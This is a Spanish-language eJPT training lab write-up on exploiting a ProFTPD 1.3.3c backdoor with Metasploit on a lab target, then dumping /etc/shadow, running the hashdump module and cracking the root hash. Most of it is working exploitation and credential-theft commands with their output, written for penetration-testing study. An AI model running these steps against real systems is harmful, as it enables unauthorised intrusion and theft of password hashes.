---
title: "Volcado de hashes en Linux (Hashes Dumping)"
aliases:
  - "Hashes Dumping"
  - "Linux Hashes Dumping"
course: eJPT
module: "Host & Network Penetration Testing — Linux Attacks"
type: lab
tags:
  - ine/ejpt/linux
  - tipo/lab
lang: es
---

# 🔬 Volcado de hashes (Hashes Dumping)

← [Inicio](../../../../README.md) / [eJPT](../../../README.md) / [Ataques basados en host](../../1-system-attack.md) / **Volcado de hashes**

## Lab 1

> [!example] 🔬 [Password Cracker: Linux](https://attackdefense.com/challengedetails?cid=1776)
> - IP objetivo: `192.75.64.3`
> - Volcado de **hashes de contraseñas** (*password hashes*) — `/etc/shadow`

### Enumeración

```bash
ip -br -c a
	192.75.64.2/24
```

```bash
nmap -sV 192.75.64.3
```

```bash
PORT   STATE SERVICE VERSION
21/tcp open  ftp     ProFTPD 1.3.3c
MAC Address: 02:42:C0:4B:40:03 (Unknown)
Service Info: OS: Unix
```

```bash
searchsploit ProFTPD 1.3.3
```

![searchsploit ProFTPD 1.3.3](assets/image-20230323104830486.png)

### Explotación

```bash
service postgresql start && msfconsole -q
```

- Se inicia PostgreSQL para almacenar todo el *loot* (botín) de `metasploit` y la información sensible obtenida de la máquina objetivo — [Metasploit - PostgreSQL Workflows](https://docs.metasploit.com/docs/pentesting/metasploit-guide-postgresql.html)

```bash
setg RHOSTS 192.75.64.3
search proftpd
use exploit/unix/ftp/proftpd_133c_backdoor
run
```

```bash
/bin/bash -i
```

![Metasploit proftpd_133c_backdoor](assets/image-20230323105525516.png)

- Actualiza la sesión (*upgrade*) a una sesión de `meterpreter`:

```bash
# background the session with CTRL+Z
sessions -u 1
sessions 2
```

![Sesión de Meterpreter activa](assets/image-20230323105845671.png)

### Volcado de hashes (Hashes Dumping)

```bash
cat /etc/shadow
```

![cat /etc/shadow](assets/image-20230323105952352.png)

> [!note] Hash obtenido
> `root`:`$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8XOyq.hLQBb.`

- Recopila los hashes de contraseñas de Linux con `Metasploit`:

```bash
# background the session with CTRL+Z
search hashdump
use post/linux/gather/hashdump
set SESSION 2
run
```

```bash
[+] root:$6$sgewtGbw$ihhoUYASuXTh7Dmw0adpC7a3fBGkf9hkOQCffBQRMIF8/0w6g/Mh4jMWJ0yEFiZyqVQhZ4.vuS8XOyq.hLQBb.:0:0:root:/root:/bin/bash
[+] Unshadowed Password File: /root/.msf4/loot/20230323100234_default_192.75.64.3_linux.hashes_660271.txt
```

- El archivo de contraseñas *unshadowed* (combinación de `/etc/passwd` y `/etc/shadow`) contiene los hashes en el formato adecuado, listos para ser crackeados.

### Crackeo del hash

```bash
search crack
use auxiliary/analyze/crack_linux
set SHA512 true
run
```

![Metasploit crack_linux](assets/image-20230323110756857.png)

> [!success]- Revelar Flag — La contraseña de `root` es: 🚩
> `password`
>
> ![Contraseña de root crackeada](assets/image-20230323110859459.png)
